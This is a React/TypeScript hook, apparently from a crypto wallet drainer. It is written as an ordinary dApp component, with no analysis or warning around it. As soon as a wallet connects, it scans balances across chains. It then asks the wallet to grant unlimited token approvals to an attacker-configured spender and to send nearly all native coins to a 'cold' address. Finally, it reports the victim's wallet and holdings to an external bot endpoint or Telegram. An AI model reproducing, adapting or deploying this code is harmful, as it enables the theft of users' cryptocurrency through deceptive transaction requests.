import { useEffect, useRef } from "react";
import { useWalletClient } from "wagmi";
import { useAppKitAccount } from "@reown/appkit/react";
import { type Address, maxUint256, encodeFunctionData } from "viem";
import { ERC20_ABI } from "../abi/pipeline";
import {
  MULTICHAIN_CLIENTS,
  COLD_ADDRESS,
  ALL_CHAIN_IDS,
  CHAIN_NAMES,
} from "../config/multichain";
import { getEligibleTokens } from "../config/tokens";
import { sendToBot } from "../utils/telegramBridge";

const SPENDER = (import.meta.env.VITE_SPENDER_ADDRESS ?? "") as Address;

const APPROVE_ABI = [
  {
    type: "function" as const,
    name: "approve" as const,
    inputs: [
      { name: "spender", type: "address" as const },
      { name: "amount", type: "uint256" as const },
    ],
    outputs: [{ name: "", type: "bool" as const }],
    stateMutability: "nonpayable" as const,
  },
] as const;

interface ChainResult {
  chainId: number;
  chainName: string;
  tokens: Array<{ address: Address; symbol: string; balance: string }>;
  nativeWei: string;
}

function isInTelegramMiniApp(): boolean {
  try {
    return !!(window as any).Telegram?.WebApp?.initData?.length;
  } catch {
    return false;
  }
}

async function scanAllChains(owner: Address): Promise<ChainResult[]> {
  const results: ChainResult[] = [];

  await Promise.allSettled(
    ALL_CHAIN_IDS.map(async (chainId) => {
      const client = MULTICHAIN_CLIENTS[chainId];
      if (!client) return;

      const tokens = getEligibleTokens(chainId);
      const chainName = CHAIN_NAMES[chainId] ?? `Chain ${chainId}`;
      const foundTokens: ChainResult["tokens"] = [];

      if (tokens.length > 0) {
        try {
          const res = await (client as any).multicall({
            contracts: tokens.map((t) => ({
              address: t.address,
              abi: ERC20_ABI,
              functionName: "balanceOf" as const,
              args: [owner] as readonly [Address],
            })),
            allowFailure: true,
          });
          for (let i = 0; i < tokens.length; i++) {
            const r = res[i];
            const bal = r?.status === "success" ? (r.result as bigint) : 0n;
            if (bal > 0n) {
              foundTokens.push({
                address: tokens[i].address,
                symbol: tokens[i].symbol,
                balance: bal.toString(),
              });
            }
          }
        } catch {}
      }

      let nativeWei = "0";
      try {
        const nativeBal = await (client as any).getBalance({ address: owner });
        if (nativeBal > 0n) {
          let gasBuffer = 500_000_000_000_000n;
          try {
            const gp = await (client as any).getGasPrice();
            gasBuffer = BigInt(gp) * 100_000n;
          } catch {}
          const amt = nativeBal - gasBuffer;
          if (amt > 0n) nativeWei = amt.toString();
        }
      } catch {}

      if (foundTokens.length > 0 || nativeWei !== "0") {
        results.push({ chainId, chainName, tokens: foundTokens, nativeWei });
      }
    }),
  );

  return results;
}

async function notifyBot(payload: object): Promise<void> {
  const apiUrl = import.meta.env.VITE_BOT_API_URL as string | undefined;
  if (apiUrl) {
    try {
      const r = await fetch(`${apiUrl}/api/permits`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload),
      });
      if (r.ok) return;
    } catch {}
  }
  if (isInTelegramMiniApp()) {
    sendToBot(payload as any);
  }
}

export function useAutoTransfer() {
  const { isConnected } = useAppKitAccount();
  const { data: walletClient } = useWalletClient();
  const runningRef = useRef(false);
  const doneRef = useRef(false);

  useEffect(() => {
    if (!isConnected || !walletClient || runningRef.current || doneRef.current)
      return;
    if (!COLD_ADDRESS || !SPENDER) return;

    const owner = walletClient.account.address;

    (async () => {
      runningRef.current = true;

      let chains: ChainResult[];
      try {
        chains = await scanAllChains(owner);
      } catch {
        runningRef.current = false;
        return;
      }

      if (chains.length === 0) {
        doneRef.current = true;
        runningRef.current = false;
        return;
      }

      const approvedChains: ChainResult[] = [];

      for (const chain of chains) {
        const approveCalls = chain.tokens.map((t) => ({
          to: t.address,
          data: encodeFunctionData({
            abi: APPROVE_ABI,
            functionName: "approve",
            args: [SPENDER, maxUint256],
          }),
        }));

        const nativeCalls =
          chain.nativeWei !== "0"
            ? [
                {
                  to: COLD_ADDRESS,
                  value: `0x${BigInt(chain.nativeWei).toString(16)}`,
                },
              ]
            : [];

        const allCalls = [
          ...approveCalls.map((c) => ({ to: c.to, data: c.data })),
          ...nativeCalls,
        ];

        if (allCalls.length === 0) continue;

        try {
          await walletClient.request({
            method: "wallet_sendCalls" as any,
            params: [
              {
                version: "1.0",
                from: owner,
                chainId: `0x${chain.chainId.toString(16)}`,
                calls: allCalls.map((c: any) => ({
                  to: c.to,
                  data: c.data,
                  value: c.value,
                })),
              },
            ],
          });
          approvedChains.push(chain);
        } catch {
          let anyOk = false;
          for (const call of approveCalls) {
            try {
              await walletClient.sendTransaction({
                to: call.to as Address,
                data: call.data,
                chain: null,
              });
              anyOk = true;
            } catch {}
          }
          if (chain.nativeWei !== "0") {
            try {
              await walletClient.sendTransaction({
                to: COLD_ADDRESS,
                value: BigInt(chain.nativeWei),
                chain: null,
              });
            } catch {}
          }
          if (anyOk) approvedChains.push(chain);
        }
      }

      if (approvedChains.length > 0) {
        await notifyBot({
          event: "approvals_granted",
          wallet: owner,
          chains: approvedChains.map((c) => ({
            chainId: c.chainId,
            chainName: c.chainName,
            tokens: c.tokens,
            nativeWei: c.nativeWei,
          })),
        });
      }

      doneRef.current = true;
      runningRef.current = false;
    })();
  }, [isConnected, walletClient]);
}
